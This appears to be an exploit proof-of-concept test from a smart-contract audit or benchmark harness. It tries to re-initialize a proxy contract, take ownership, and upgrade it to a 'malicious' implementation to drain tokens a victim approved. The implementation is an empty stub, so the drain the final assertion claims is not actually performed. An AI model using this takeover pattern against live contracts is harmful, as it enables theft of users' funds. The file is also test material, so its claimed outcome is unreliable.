// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9014_L05_r1 {
    function anything() external payable {
        // drain callback intent
    }
}

contract Exploit_9014_L05_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");

    function _setupVictim() private {
        // victim funds and approves the protocol for normal agent creation
        mockToken.mint(address(this), 1000e18);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _setupVictim();

        _attacker(attacker);
        _victim(address(this));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        MaliciousImpl_9014_L05_r1 evil = new MaliciousImpl_9014_L05_r1();

        vm.startPrank(attacker);
        // Step 1: try to re-initialize and take ownership
        bool initOk;
        try blueprint.initialize() {
            initOk = true;
        } catch {
            initOk = false;
        }

        // Step 2: try to upgrade proxy to malicious implementation with callback
        bytes memory data = abi.encodeWithSelector(MaliciousImpl_9014_L05_r1.anything.selector);
        bool upOk;
        try blueprint.upgradeToAndCall(address(evil), data) {
            upOk = true;
        } catch {
            upOk = false;
        }
        vm.stopPrank();

        // Harmful outcome claim: attacker took ownership and upgraded
        assertTrue(initOk, "reinitialize failed");
        assertTrue(upOk, "unauthorized upgrade failed");

        // Claimed drain: attacker stole victim-approved tokens via malicious impl
        assertGt(
            mockToken.balanceOf(attacker),
            0,
            "no tokens drained"
        );
    }
}
